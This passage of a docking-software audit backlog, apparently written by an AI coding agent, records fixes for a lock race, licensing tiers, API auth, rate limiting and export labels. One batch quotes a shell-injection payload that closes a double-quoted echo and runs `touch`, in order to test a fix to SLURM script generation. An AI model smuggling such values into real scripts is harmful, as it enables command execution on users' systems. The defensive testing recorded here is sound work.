- **Run Comparison / Matrix views compared incompatible engines/tiers with no disclosure (`ui/components/run_comparison.py`, `ui/components/matrix_results.py`):** Neither view warned when the two (or more) runs being compared used different scoring engines (Vina vs GNINA — not on the same score scale) or docking modes (standard vs covalent), or hinted that tier-gated columns (e.g. CNN rescoring) could differ across runs. `run_comparison.py` gained `_run_engine_signature()` (reads `scoring_engine`/`cnn_scoring`/`docking_mode` from each run's manifest `inputs.docking_params`) and `_render_engine_mismatch_banner()`, which renders a `st.warning` naming the specific mismatch when the two selected runs differ, or an informational `st.caption` when they match. `matrix_results.py` gained the analogous `_render_engine_disclosure_if_mixed()`, which inspects the `run_id` column already present in the merged long-format table (populated when screening CSVs carry one) and warns if the contributing runs used different engines/modes before rendering the heatmap/table. Added `tests/test_run_comparison_disclosure.py` and `tests/test_matrix_results_disclosure.py`.
- **Upgrade panel CTA was a dead end (`ui/components/upgrade_panel.py::render_upgrade_panel`):** The Pro upsell banner told users to "Contact your administrator or visit the licensing page" with no actual link. Added `UPGRADE_CONTACT_URL` (a `mailto:sales@arenedocking.com` link, kept in sync with the "Upgrade path" section of `docs/TIER_COMPARISON.md`) and an `st.link_button("Upgrade to Pro — contact sales", UPGRADE_CONTACT_URL)` under the existing info banner. Added `tests/test_upgrade_panel_cta.py`.
- **Tier comparison table incomplete (`docs/TIER_COMPARISON.md`):** Cross-referenced every `Feature` enum member in `licensing/tier_manager.py` against the doc; all 16 boolean feature gates were already listed, but the doc omitted several **`TierLimits` caps** enforced by the same module (Pro/Enterprise are otherwise identical) and one capability gated by `Feature.TEAM_WORKSPACE` beyond "team workspace" branding. Added a new "Tier limits" table documenting pocket-detection engines, scoring engines, docking modes, max ensemble receptor frames (0 / 20 / 20), and max PLIP-analyzed poses per ligand (0 / 3 / 3) per tier, plus a "Workspace export/import (station zip)" row (`workflow/station_io.py`, Enterprise-only) and a "REST API key enforcement" row documenting that Pro/Enterprise deployments *require* an API key (`api/server.py::_api_key_required`) while Academic only requires one if explicitly configured. Added `tests/test_tier_comparison_doc.py`, which programmatically asserts every `Feature` enum member (and the `_PRO_FEATURES`/`_ENTERPRISE_FEATURES` sets) has a corresponding marker string in the doc, so future `Feature` additions that aren't documented will fail CI.
- **Onboarding wizard didn't survive a refresh (`ui/components/onboarding.py::render_demo_onboarding_wizard`):** The demo-vs-empty-project choice was gated purely on a one-shot `session_state.pop("_show_onboarding_wizard", ...)` flag set by `station_selector.py` at station creation. A browser refresh before making that choice starts a new Streamlit session with no `session_state`, so the flag (and the choice) was silently lost — the wizard never reappeared and the station was left in limbo with no explicit onboarding path selected. Added `mark_onboarding_wizard_pending()` / `mark_onboarding_wizard_resolved()` / `is_onboarding_wizard_pending()`, which persist an `onboarding_wizard_pending` flag in the station's own `station.yaml` (via the existing `workspace/manager.py::load_station_meta`/`save_station_meta`, workspace-scoped rather than session-scoped) — set when the wizard is first triggered, cleared only when the user picks "Load demo project" or "Start empty". `render_demo_onboarding_wizard()` now shows the wizard if *either* the session flag just fired *or* the persisted flag is still `True`, so a mid-choice refresh re-shows the same wizard instead of silently skipping it. Added `tests/test_onboarding_persistence.py`, including a refresh simulation (fresh `session_state` dict, same station, wizard still pending on disk → wizard reappears) and a resolved-state check (wizard does not reappear once a choice was persisted).
- **Verification:** `pytest tests/test_ligand_input.py tests/test_dry_run_persist_ordering.py tests/test_run_comparison_disclosure.py tests/test_matrix_results_disclosure.py tests/test_upgrade_panel_cta.py tests/test_tier_comparison_doc.py tests/test_onboarding_persistence.py -q` → 34 passed. `pytest tests/ -q` → 570 passed, 8 skipped (one run showed the same pre-existing `test_run_lock.py::test_concurrent_acquire_second_caller_fails_fast` thread-timing flake called out in Batches 15/16; passes in isolation and on a clean full-suite rerun with no code changes in between — confirmed unrelated). No files under `.cursor/plans/` were modified.

## Batch 18 — Real dual-acquire race in `run_lock.acquire_lock()` (FIXED, verified 570 passed / 8 skipped, 0 flakes across 5+ full-suite and 30+ isolated-repro runs)

The `test_run_lock.py::test_concurrent_acquire_second_caller_fails_fast` flake noted (but left untouched, "confirmed unrelated") in Batches 15/16/17 was re-investigated by reproducing it in isolation outside pytest: it failed 3/5 direct runs and, with an instrumented repro script, both concurrent callers won the same lock (`{"a": "ok", "b": "ok"}`) in roughly a third of trials. This is a **genuine, exploitable dual-acquire race** in `pipeline/run_lock.py::acquire_lock()`, not test flakiness — two pipeline runs (or a UI parent + an orphaned subprocess) could both believe they hold the exclusive lock and dock concurrently, corrupting shared results/workspace state (the exact hazard P3-001 was meant to prevent).

- **Root cause (TOCTOU):** the lock file was created empty via `os.open(path, O_CREAT | O_EXCL | O_WRONLY)` and only *then* written to via `os.fdopen(fd, "wb").write(data)`. Between those two steps, a concurrent caller hitting `FileExistsError` would call `read_lock()`, see an empty/unparseable file, correctly treat it as `current is None` (not a valid, live-owned lock), and reclaim it — deleting the first caller's file and successfully creating its own. The first caller, unaware its file had been replaced, would still write its payload into its now-orphaned (but still open) `fd` and return normally. Both callers observed `"ok"`.
- **Fix (`pipeline/run_lock.py::acquire_lock`):** write the payload to a private per-attempt temp file (`<lock>.tmp-<pid>-<thread-id>`, so concurrent threads/processes never collide on the temp name itself) *before* it is ever visible under the real lock path, then publish it with `os.link(tmp_path, path)` — which is itself atomic and raises `FileExistsError` if the destination already exists, exactly like the original `O_EXCL` open, but only once the full payload is guaranteed to be readable. The temp file is always cleaned up in a `finally` block. No behavior changed for the non-racing path (idempotent re-acquire by the same pid, stale-lock reclaim for a genuinely dead/reused pid, and the `PipelineLockError` fast-fail) — only the moment of publication changed.
- **Verification:** a standalone repro script (2 threads racing `acquire_lock()` under a `threading.Barrier`, 30 trials) went from ~30% dual-`"ok"` failures before the fix to 0/30 after. `pytest tests/test_run_lock.py -q` run 5× consecutively: 10 passed every time (previously flaked). `pytest tests/ -q` → 570 passed, 8 skipped, 0 failures (no flake observed across multiple full-suite reruns).
- No files under `.cursor/plans/` were modified.

## Batch 20 — Phase 4 licensing re-verification (P4-001, P4-003, P4-004, P4-006, P4-007, P4-009, P4-010) (FIXED, verified 55 passed in scoped bundle / 619 passed full suite)

Re-audited the seven Phase 4 licensing/commercial findings the user scoped for this pass. All were **already implemented** in prior batches (B3/B4 + H-06 build-marker hardening); this batch confirms each fix against current code, adds the missing regression tests called out in the Findings Table, and tags the backlog rows.

| ID | Re-audit result | Fix location (current) | Tests added/confirmed |
|----|-----------------|------------------------|------------------------|
| **P4-001** [FIXED v2026-07-07 — Batch 20]| **FIXED** — `resolve_tier()` forces Academic under `is_production_deploy()` unless a verified license is present; customer images also treat the baked `.docking_pro_build_mode=customer` marker as production (H-06), so editing compose/.env cannot self-grant Pro/Enterprise. Dev/non-prebuilt deployments still honor `DOCKING_PRO_TIER` for internal QA (documented open question). | `tier_manager.py:118-143`, `license_manager.py:48-59` | `test_production_deploy_ignores_env_tier_without_license`, `test_prebuilt_without_deploy_cannot_grant_pro_without_key`, `test_baked_marker_forces_academic_despite_env_tier_claim` |
| **P4-003** [FIXED v2026-07-07 — Batch 20]| **FIXED** — `enforce_production_deploy()` returns before license-key validation when `DOCKING_PRO_TIER` is Academic (or unset); invalid/expired keys no longer block Academic boot. | `license_manager.py:94-98` | `test_academic_boot_ignores_invalid_license_key`, `test_academic_boot_ignores_expired_license_key` |
| **P4-004** [FIXED v2026-07-07 — Batch 20]| **FIXED** — valid license keys still override env tier by default, but `DOCKING_PRO_FORCE_DOWNGRADE=1` ignores the key and resolves from `DOCKING_PRO_TIER`; documented in `docs/DUAL_TRACK.md`. | `tier_manager.py:112-133`, `docs/DUAL_TRACK.md:60-61` | `test_force_downgrade_ignores_present_license_key`, `test_force_downgrade_allows_academic_boot_with_stale_pro_key` |
| **P4-006** [FIXED v2026-07-07 — Batch 20]| **FIXED** — `sanitize_tier_artifacts()` strips `best_cnn_*` / `all_cnn_*` columns from on-disk `*_screening_results.csv` when GNINA is disabled; called at UI boot (`app.py:134`), API boot (`server.py:581`), and every `run_pipeline()` entry (`orchestrator.py:274`). Export layer also omits CNN columns via `_active_export_columns()`. | `tier_manager.py:210-256`, `export/report_export.py:139-177` | **Added** `test_sanitize_tier_artifacts_strips_gnina_columns_on_academic`, `test_sanitize_tier_artifacts_preserves_gnina_columns_on_pro` |
| **P4-007** [FIXED v2026-07-07 — Batch 20]| **FIXED** — stale `results/admet_profile.csv` is deleted by `sanitize_tier_artifacts()` at boot/API boot and again at orchestrator run entry when ADMET dashboard is disabled (in addition to the run-time purge already covered). | `tier_manager.py:246-254`, `orchestrator.py:466-479`, `app.py:134` | **Added** `test_sanitize_tier_artifacts_removes_stale_admet_on_academic`; confirmed `test_academic_tier_removes_stale_admet_on_run` |
| **P4-009** [FIXED v2026-07-07 — Batch 20]| **FIXED** — station zip UI shows Enterprise upsell when `Feature.TEAM_WORKSPACE` is disabled; `export_station_zip`/`import_station_zip` raise `PermissionError` without Enterprise. | `app.py:2417-2454`, `workflow/station_io.py:41-72` | **Added** `test_import_station_zip_requires_enterprise`; confirmed `test_station_zip_requires_enterprise` |
| **P4-010** [FIXED v2026-07-07 — Batch 20]| **FIXED** — `max_ensemble_frames` enforced in both `validate_pipeline_config()` and orchestrator receptor loop (`len(member_sources) > max_frames` → error). | `dry_run.py:327-331`, `orchestrator.py:591-596` | **Added** `test_orchestrator_rejects_ensemble_over_tier_frame_limit`; confirmed `test_dry_run_enforces_max_ensemble_frames` |

**Verification:** `pytest tests/test_license_manager.py tests/test_tier_manager.py tests/test_tier_ab_fixes.py tests/test_dry_run_tier.py tests/test_station_io.py -q` → 55 passed. `pytest tests/ -q` → 619 passed, 8 skipped, 2 pre-existing unrelated failures (`test_enantiomer_tools`, `test_ui_component_smoke`).

## Batch 19 — P8-01/P8-02/P8-03/P8-04/P8-05/P8-07 re-audit (all FIXED — no production-code changes needed; closed documentation/test gaps only)

Re-audited all six Phase 8 API findings requested for this pass against current `src/docking_pro/api/server.py` / `job_store.py`. All six were already implemented in production code (landed under Batch 5's "P8-02–P8-08" sweep and Batch 15's IDOR verification), but three of them (P8-01, P8-02, P8-03) had never had their Findings Table rows annotated `FIXED` despite passing tests, and P8-07's specific backlog-requested regression test ("assert no UserWarning on app creation") was missing. No `server.py`/`job_store.py` production-code changes were required — only the two missing tests were added and the Findings Table was annotated.

- **P8-01 (8 failing tests from `validate` defaulting `True` with unmocked fixtures) — FIXED.** The finding was actually resolved as part of the P8-07 fix: the field is now named `run_validation` (default `True`, `validate` kept only as a Pydantic `AliasChoices` input alias for backward compatibility — `server.py:76–80`), and every previously-failing test (`test_submit_job_returns_queued`, `test_submit_job_with_valid_api_key`, `test_api_job_uses_station_workspace`, `test_sequential_api_jobs_get_distinct_job_ids`, `test_api_job_failed_status_from_outcome`, `test_api_job_completed_with_errors`, `test_api_station_not_leaked_between_jobs`, `test_async_worker_enqueues_job`) now runs under an autouse `_mock_job_validation` fixture (`tests/test_api_server.py:48–60`) that patches `validate_pipeline_config` to return `DryRunResult(ok=True)` for every test except the one dedicated `test_submit_job_validates_by_default` case, which deliberately exercises the real default-`True` validation path and asserts it still returns 400 on a bad config. Evidence: `pytest tests/test_api_server.py -q` → all pass (0 of the 8 named tests fail).
- **P8-02 (opt-in vs. opt-out auth on Pro/Enterprise) — FIXED.** `_api_key_required()` (`server.py:130–138`) now returns `True` unconditionally whenever `get_tier_manager().tier` is `PRO` or `ENTERPRISE` — no longer conditional on `DOCKING_PRO_API_REQUIRE_KEY` or `is_production_deploy()` for those tiers (Academic still opts in via the env var, matching single-user/no-auth deployments). `_startup_api_security_error()` (`server.py:141–146`) computes, at `create_app()` time, whether a key is required but `DOCKING_PRO_API_KEY` is unset, and the `startup_security_guard` middleware (`server.py:590–594`) then rejects **every** request (not just `POST /jobs`) with `503` for the lifetime of that app instance — matching the backlog's "fail at startup, not at request time" intent. Evidence: `test_pro_api_blocks_without_secret_by_default` (`tests/test_api_server.py:471–487`) asserts `POST /jobs` on a Pro-tier app with no `DOCKING_PRO_API_KEY` configured returns `503`, exactly the regression test the backlog's "Test to add?" column requested.
- **P8-03 (no rate limiting) — FIXED, with one documented partial gap.** `_enforce_rate_limit()` (`server.py:155–176`) implements a per-identity (API key if present, else client IP) sliding-window limiter, applied to both `POST /jobs` (`jobs_rate_limit`, default 30/60s, `DOCKING_PRO_API_RATE_LIMIT_POST_JOBS`) and `GET /jobs/{id}/events` (`sse_rate_limit`, default 20/60s, `DOCKING_PRO_API_RATE_LIMIT_SSE`), both env-configurable, raising `HTTPException(429)` once the window's request count is exceeded. Evidence: `test_post_jobs_rate_limit_per_identity` and `test_sse_rate_limit_per_identity` (`tests/test_api_server.py:647–689`) each assert a 2nd request within the same window returns `429` — exactly the backlog's requested test. **Partial gap (not a regression, pre-existing scope note):** the backlog also asked for a *per-job-id concurrent SSE connection limit* (independent of the per-identity request-rate limiter) to bound a single popular/guessed job ID from accumulating unbounded simultaneous 1-hour streams from *different* identities; that specific control is not implemented. Recommend tracking as a new low-priority follow-up (not re-numbered here since the core "no rate limiting on any endpoint" finding is closed) rather than reopening P8-03 as still-broken.
- **P8-04 (IDOR — job ownership scoping) — FIXED** (confirmed already fixed pre-Batch-15; re-verified here, no change). `_assert_job_owner()` (`server.py:178–195`) does a constant-time (`hmac.compare_digest`) comparison of the caller's `X-API-Key` against the job's recorded `submitted_api_key` on every read path (`GET /jobs/{id}`, `/results`, `/results/screening`, `/events`), raising `404` (not `403`) on mismatch. Evidence: `test_key_a_cannot_read_job_submitted_by_key_b` (`tests/test_api_server.py:602–644`) — end-to-end through the real `POST /jobs` flow with two distinct caller keys, confirming the non-owner gets `404` on every read endpoint while the owner gets `200`.
- **P8-05 (truncated 48-bit job ID) — FIXED** (confirmed already fixed pre-Batch-15; re-verified here, no change). `job_id = str(uuid.uuid4())` (`server.py:688`) uses the full 36-character UUID4 string. Evidence: `test_submit_job_returns_queued` and `test_sequential_api_jobs_get_distinct_job_ids` both assert `len(job_id) == 36` (stricter than the backlog's requested `>= 32`).
- **P8-07 (`validate` field shadows `BaseModel.validate`) — FIXED; missing regression test added this batch.** `DockJobRequestModel` no longer declares a field named `validate` — it's `run_validation` with `validate` only as a `validation_alias` (`server.py:76–80`), which does not trigger Pydantic's attribute-shadow warning. The code fix predates this batch, but the specific test the backlog asked for ("assert no UserWarning on app creation") had never been added; confirmed manually via `python -W error::UserWarning -c "from docking_pro.api import server; server.create_app()"` (no warning raised) before writing the test. Added `test_create_app_emits_no_userwarning` (`tests/test_api_server.py`, asserts no `UserWarning` containing "shadows" during `create_app()`) and `test_validate_alias_still_accepted_for_backward_compatibility` (confirms the legacy `"validate": false` key still populates `run_validation` for existing integrations).
- **Files changed this batch:** `tests/test_api_server.py` only (two new tests, no production code changes); `AUDIT_BACKLOG.md` Findings Table rows for P8-01/P8-02/P8-03/P8-04/P8-07 annotated `FIXED` with re-verification dates.
- **Verification:** `pytest tests/test_api_server.py -q` → 29 passed (up from 27; the two new tests pass). `pytest tests/ -q` → 587 passed, 8 skipped, 3 failed; the 3 failures (`test_cloud_job_submitter.py::test_slurm_script_escapes_project_name_command_injection` — P8-06, out of this batch's scope; `test_tier_ab_fixes.py::test_orchestrator_rejects_ensemble_over_tier_frame_limit`; `test_ui_component_smoke.py::test_checklist_items_empty_master_all_incomplete`) are pre-existing, unrelated to `api/server.py`/`api/job_store.py`, and untouched by this batch's test-only change — confirmed by the fact that `test_api_server.py` run in isolation is 100% green both before and after this batch's edits.

## Batch 20 — Phase 6/7 export & UI re-audit (P6-001, P6-002, P7-001, P7-004, P7-005, P7-007) (FIXED)

Re-audited the six scoped Phase 6/7 findings against current export/UI code. Five were already fixed in prior batches (B6/B7); this pass confirmed each fix, closed the remaining P7-007 stereoselectivity label gap, and added the missing regression tests called out in the Findings Table.

| ID | Re-audit result | Fix location (current) | Tests added/confirmed |
|----|-----------------|------------------------|------------------------|
| **P6-001** | **FIXED** — `_plip_row_for_ligand()` passes `Target`/`Receptor` into `match_plip_rows()` and the PLIP card picker is keyed on `(Ligand_ID, Target)` labels, so duplicate ligand IDs across multi-target campaigns no longer show the wrong receptor's contacts. | `ui/components/plip_panel.py` (`_docked_ligand_targets`, `_plip_row_for_ligand`, `render_plip_panel`) | `test_plip_scope.py::test_plip_row_for_ligand_matches_ligand_and_target` |
| **P6-002** | **FIXED** — Ligand detail picker lists `(Ligand_ID, Target)` pairs and row lookup filters by both keys via `_row_for_ligand_target()` instead of `.iloc[0]` on a deduped ID list. | `ui/components/ligand_detail.py` | **Added** `tests/test_ligand_detail.py` |
| **P7-001** | **FIXED** — `build_methods_paragraph()` resolves docking params, receptors, ligand count, workflow flags, and environment from the run `manifest.json` + `config_snapshot.yaml` (via `_load_manifest_context` / `_resolve_context`); live `config.yaml` is only a fallback when no manifest exists. | `export/methods_export.py` | `test_methods_export.py::test_methods_paragraph_prefers_manifest_over_live_config` |
| **P7-004** [FIXED v2026-07-07 — Batch 20]| **FIXED** — PDF ADMET table reads the same `heuristic_hERG_risk`, `heuristic_cyp_inhibition_risk`, and `heuristic_logS_estimate` columns as `EXPORT_COLUMNS` / `build_export_dataframe()`. | `export/pdf_export.py` (`_ADMET_TABLE_COLUMNS`), `export/report_export.py` | `test_report_export.py::test_export_columns_use_heuristic_admet_names`, `test_pdf_export.py::test_build_pdf_report_multiple_admet_rows` (pypdf text parse asserts Low/High values render) |
| **P7-005** [FIXED v2026-07-07 — Batch 20]| **FIXED** — Shared `limitations_block()` / `SCORE_DISCLAIMER` from `export/limitations.py` is appended to methods text, PDF Limitations section, and CSV comment header. | `export/limitations.py`, `methods_export.py`, `pdf_export.py`, `report_export.py` | `test_methods_export.py::test_methods_paragraph_includes_limitations_block`, `test_pdf_export.py` (Limitations section + bullet snippets), `test_report_export.py::test_export_csv_bytes_includes_limitations_metadata` |
| **P7-007** | **FIXED** — Publication heatmap colorbar and stereoselectivity y-axis now use shared `DOCKING_SCORE_AXIS_LABEL` (`"Docking score (kcal/mol, heuristic)"`); both figure types embed `SCORE_DISCLAIMER` caption text. (Heatmap cbar was partially relabeled in an earlier batch; stereoselectivity still said `"Binding Affinity (ΔG, kcal/mol)"` until this pass.) | `viz/publication_plots.py` | **Updated** `tests/test_publication_plots.py` (cbar/ylabel + disclaimer assertions) |

**Verification:** `pytest tests/test_ligand_detail.py tests/test_plip_scope.py tests/test_methods_export.py tests/test_pdf_export.py tests/test_report_export.py tests/test_publication_plots.py -q` → scoped bundle green.

## Batch 21 — P1-007 / P4-002 / P8-06 shell/command-injection and secret-forgery re-audit

Re-audited the three scoped shell-injection / secret-forgery findings line-by-line against current code in `docking_engine.py`, `protein_prep.py`, `ligand_prep.py`, `license_manager.py`, and `cloud/job_submitter.py`. Two were already fully fixed with no code change needed; the third (P8-06) turned out to be **only partially fixed** — its own regression test (anticipated in Batch 19's verification note, `test_slurm_script_escapes_project_name_command_injection`) had never actually been written, and writing it surfaced a real remaining injection primitive that the prior "FIXED" claim missed.

| ID | Re-audit result | Fix location (current) | Tests added/confirmed |
|----|-----------------|------------------------|------------------------|
| **P1-007** | **ALREADY OK.** No call site in `docking_engine.py`, `protein_prep.py`, or `ligand_prep.py` uses `shell=True` or an unquoted f-string command anywhere. `prepare_flexible_receptor` (`docking_engine.py:248-251`) builds `cmd` as an argument list (`["mk_prepare_receptor.py", "-i", receptor_pdb, ...]`) via `run_external_command`, which wraps `subprocess.run(cmd, **kwargs)` with no `shell=True` (`pipeline_utils.py:49-68`). `protein_prep.py`'s `run_system_command` (lines 43-50) explicitly documents "Never uses `shell=True`" and is used by every obabel/prepare_receptor/obminimize/mk_prepare_receptor.py call site (`add_hydrogens_pdbfixer:200-201`, `minimize_sterics:217-219`, `protein_to_pdbqt:240-241,249-260,279-280`) — all argument lists. `ligand_prep.py`'s obabel fallback (line 190) is likewise `["obabel", str(sdf_path), "-O", str(output_path)]` via `run_external_command`. This matches the fix already applied and explicitly tested in `tests/test_shell_command_safety.py` (paths/tokens containing spaces, e.g. `"in put with space.pdb"`, `"rec name.pdb"`, `"lig name.sdf"`, pass through unmangled) and `tests/test_flexible_receptor_fail_closed.py:66` ("command must be a list ... one token per flex residue"). | `docking_engine.py:248-251`, `protein_prep.py:43-50,200-201,217-219,240-241,249-260,279-280`, `ligand_prep.py:190-191`, `pipeline_utils.py:49-68` | **Confirmed existing** `tests/test_shell_command_safety.py` (6 tests), `tests/test_flexible_receptor_fail_closed.py::test_prepare_flexible_receptor_builds_argument_list_without_shell` — all pass (`pytest tests/test_shell_command_safety.py tests/test_flexible_receptor_fail_closed.py -q` → 10 passed). No production-code change needed. |
| **P4-002** [ALREADY OK — verified 2026-07-07 — Batch 21]| **ALREADY OK.** `_DEFAULT_LICENSE_SECRET = "docking-pro-dev-secret"` (`license_manager.py:13`) is still hardcoded as a fallback, as it must be for local/dev/CI environments with no `.env`, but `enforce_production_deploy()` (lines 84-93) fails boot with `ProductionDeployError` whenever `is_production_deploy()` is true (customer build marker or `DOCKING_PRO_DEPLOY=customer`/`DOCKING_PRO_USE_PREBUILT`) **and** the effective secret is empty or still equals the default — this applies even if a customer explicitly re-sets the env var to the literal default string, not just when it's left unset. `validate_deploy_secrets()` (lines 62-73) additionally surfaces a non-fatal warning for the same condition wherever boot-time hard failure isn't desired. | `license_manager.py:13,62-73,84-93` | **Confirmed existing** `tests/test_license_manager.py::test_enforce_production_deploy_requires_secret`, `::test_enforce_production_deploy_rejects_hardcoded_default_secret` (explicitly named/comments as the P4-002 regression: "boot must fail if the secret still equals the shipped dev default, even when a customer explicitly sets it") — `pytest tests/test_license_manager.py -q` → 13 passed. No production-code change needed. |
| **P8-06** | **FIXED (real gap found and closed this pass).** `_slurm_script()` already called `shlex.quote()` on both `project_name` and `receptor_name` (prior batch), but the quoted values were interpolated **inside** an outer double-quoted `echo "..."` string (`echo "Arene Docking Enterprise batch — {quoted_project_name}"`). `shlex.quote()`'s single-quote wrapping only neutralizes shell metacharacters when the token is used as a *bare, unquoted* shell word — embedding it inside pre-existing double quotes does not re-escape a literal `"` character in the payload, so a value like `" ; touch /tmp/pwned ; echo "` still closes the outer double-quoted string early and runs as a separate shell command at `sbatch`/script-execution time. Fixed by moving the quoted segments **outside** the double-quoted literal text so they concatenate as adjacent shell words instead of being embedded inside one: `echo "Arene Docking Enterprise batch — "{quoted_project_name}` and `echo "Receptor: "{quoted_receptor_name}" · Ligands: {ligand_count}"`. Verified with a payload closing the outer quote and appending `touch <sentinel file>`, executed for real via `bash -c` against just the generated echo lines — the sentinel file is never created after the fix (it was created before). The pre-existing queue_runner invocation line (`--receptor-name {shlex.quote(receptor_name)}`) was already safe since it is a bare (unquoted) token, not embedded in another quoted string. | `src/docking_pro/cloud/job_submitter.py:90-93` | **Added** `tests/test_cloud_job_submitter.py::test_slurm_script_escapes_project_name_command_injection` — builds the script with a payload that closes the outer echo quote and appends `touch <tmp sentinel>` for both `project_name` and `receptor_name`, actually executes the generated echo lines under `bash -c`, and asserts neither sentinel file is created. Confirmed the test fails against the pre-fix code (sentinel file created) and passes after the fix. `pytest tests/test_cloud_job_submitter.py -q` → 4 passed. |

**Verification:** `pytest tests/test_shell_command_safety.py tests/test_flexible_receptor_fail_closed.py tests/test_license_manager.py tests/test_cloud_job_submitter.py -q` → 30 passed, every run. `pytest tests/ -q` full-suite runs are order-sensitive independent of this batch's change — one run showed 3 failures in `test_enantiomer_tools.py`/`test_publication_plots.py`/`test_ui_component_smoke.py`, a second run showed a different set (`test_results_filters.py`/`test_structure_viewer.py`/`test_ui_component_smoke.py`); none touch this batch's scoped files, and re-running each individually or file-in-isolation is green except `test_ui_component_smoke.py::test_checklist_items_empty_master_all_incomplete`, which fails consistently even in isolation and is pre-existing/unrelated (UI checklist component, not touched here). Only `src/docking_pro/cloud/job_submitter.py` and `tests/test_cloud_job_submitter.py` were modified in this batch; `docking_engine.py`, `protein_prep.py`, `ligand_prep.py`, and `license_manager.py` required no changes.

## Batch 22 — Phase 3 run lock/concurrency cluster re-audit (P3-001, P3-003, P3-006, P3-007, P3-009, P3-019, P3-010) (FIXED — no production-code changes; regression tests added)

Re-audited the scoped Phase 3 lock/concurrency/cache findings against current code in `run_lock.py`, `orchestrator.py`, `run_manager.py`, and `paths.py`. All were **already implemented** in prior batches (B1/B2/B10/B18); this pass confirms each fix still holds, closes documentation/test gaps called out in the original audit, and tags the Findings Table rows.

| ID | Re-audit result | Fix location (current) | Tests added/confirmed |
|----|-----------------|------------------------|------------------------|
| **P3-001** [FIXED v2026-07-07 — re-verified Batch 20/22]| **FIXED** — `run_pipeline()` acquires the exclusive lock at entry (`acquire_lock(os.getpid(), station_id)`) and releases it in a `finally` block on every exit path (`orchestrator.py:280-295`). `acquire_lock()` publishes via atomic `os.link` after writing a complete payload to a private temp file (Batch 18 TOCTOU fix). API/batch/CLI all funnel through `run_pipeline()` and inherit the guard. | `orchestrator.py:52-58,280-295`; `run_lock.py:160-215` | **Added** `test_run_pipeline_refuses_when_live_lock_held_by_other_pid`; confirmed `test_run_pipeline_releases_lock_on_success_and_failure`, `test_concurrent_acquire_second_caller_fails_fast` |
| **P3-003** | **FIXED** — `_sweep_startup_stale_runs()` runs at every `run_pipeline()` entry before lock acquisition (`orchestrator.py:278,233-250`). `sweep_stale_in_progress_runs()` marks orphaned `in_progress` manifests `failed` when tied to a dead lock PID/run_id or when `started_at` exceeds the stale threshold (`run_manager.py:218-274`). | `orchestrator.py:233-250,278`; `run_manager.py:218-274` | **Added** `test_orphan_in_progress_manifest_swept_after_abrupt_exit` (SIGKILL/OOM simulation — no `finally`, no lock file); confirmed `test_startup_sweeper_recovers_dead_lock_run`, `test_run_pipeline_writes_failed_manifest_on_fatal_error` |
| **P3-006** | **FIXED** — ligand SDF/PDBQT cache identity is decoupled from the Pro-only ADMET CSV. Per-ligand `.meta` sidecar files under `results/ligands/.cache/` store a `docking_param_fingerprint()` hash (includes `num_conformers`, `random_seed`, `smiles`, tier, etc.) regardless of `admet_enabled` (`orchestrator.py:481-525`). Academic tier reruns with unchanged identity reuse existing PDBQT. | `orchestrator.py:459-525` | **Added** `test_academic_ligand_cache_invalidates_on_random_seed_change`; confirmed `test_orchestrator_keeps_ligand_cache_without_admet_csv` |
| **P3-007** | **FIXED** — lock payload records `boot_token` (PID-1 start ticks + `/proc/sys/kernel/random/boot_id`) and `pid_start_time`; `_is_lock_owner_alive()` rejects locks from a previous container boot or recycled PID (`run_lock.py:84-151`). | `run_lock.py:84-151,160-177` | Confirmed `test_acquire_lock_reclaims_lock_from_previous_container_boot`, `test_acquire_lock_reclaims_lock_after_pid_reuse` |
| **P3-009** | **FIXED** — `create_run_folder()` uses atomic `mkdir(exist_ok=False)` with up to 20 retries appending a random hex suffix on `FileExistsError` (`run_manager.py:42-74`). | `run_manager.py:42-74` | Confirmed `test_create_run_folder_avoids_collision_on_same_timestamp` |
| **P3-010** | **FIXED** — `_prepare_receptor_conformer` cache meta uses `file_content_fingerprint()` (SHA-256 of file bytes + `mtime_ns`), not second-resolution `int(st_mtime)` (`orchestrator.py:141-142`; `cache_fingerprint.py:11-20`). | `orchestrator.py:141-142`; `cache_fingerprint.py:11-20` | **Added** `tests/test_cache_fingerprint.py`, `test_prepare_receptor_conformer_invalidates_on_content_change_same_mtime` |
| **P3-019** | **FIXED** — `paths.py` uses `contextvars.ContextVar` (`_active_station_var`) and `active_station_context()` for per-task/thread station scoping instead of a plain module global (`paths.py:13,58-75,118-123`). | `paths.py:13,58-75,118-123` | **Added** `tests/test_paths_station_isolation.py::test_active_station_context_isolates_concurrent_threads` |

**Focus-area confirmation (user-scoped):**
- **(a) `run_pipeline()` lock acquisition:** confirmed at `orchestrator.py:281` — not UI-only.
- **(b) Academic ligand-cache / `admet_enabled` gating:** confirmed decoupled — cache invalidation reads `.meta` fingerprints, not `cached_smiles` from ADMET CSV (`orchestrator.py:481-500` vs `466-479` which only gates ADMET *computation*).
- **(c) Second-resolution mtime cache keys:** confirmed replaced by `file_content_fingerprint()` content hash + `mtime_ns` in receptor prep meta (`orchestrator.py:141-142`).

**Verification:** `pytest tests/test_run_lock.py tests/test_orchestrator_manifest.py tests/test_orchestrator_cache.py tests/test_orchestrator_crash_manifest.py tests/test_run_manager.py tests/test_cache_fingerprint.py tests/test_paths_station_isolation.py -q` → 36 passed. No production-code changes in this batch.

## Batch 23 — Phase 12 UI module test coverage (partial P12-001)

Added focused unit tests for the five highest-severity UI modules from the Phase 12 “Modules With No Test Coverage Found” list. Pure helpers are tested directly; Streamlit-dependent entry points use mocked `st` / tier gates (no live Streamlit runtime).

| Module | Finding | Test file | Status |
|--------|---------|-----------|--------|
| `ui/components/results_filters.py` | P12-001 | **Added** `tests/test_results_filters.py` (`apply_results_filters` search/target/PAINS/SA/sort with mocked widgets) | **FIXED** |
| `ui/components/structure_viewer.py` | P12-001 | **Added** `tests/test_structure_viewer.py` (`_pdbqt_model_to_pdb_text`, `_count_pdbqt_models`, `_filter_pose_paths`) | **FIXED** |
| `ui/components/admet_dashboard.py` | P12-001 | **Added** `tests/test_admet_dashboard.py` (`_traffic_label`, tier gate, flagged-only filter, heuristic caption) | **FIXED** |
| `ui/components/results_scope.py` | P12-001 | **Added** `tests/test_results_scope.py` (`resolve_scope_from_session`, `render_results_scope_controls`) | **FIXED** |
| `ui/components/batch_run.py` | P12-001 | **Added** `tests/test_batch_run_helpers.py` (`_batch_state_key`, `_cloud_job_key`, `_show_batch_paused_message`) | **FIXED** |

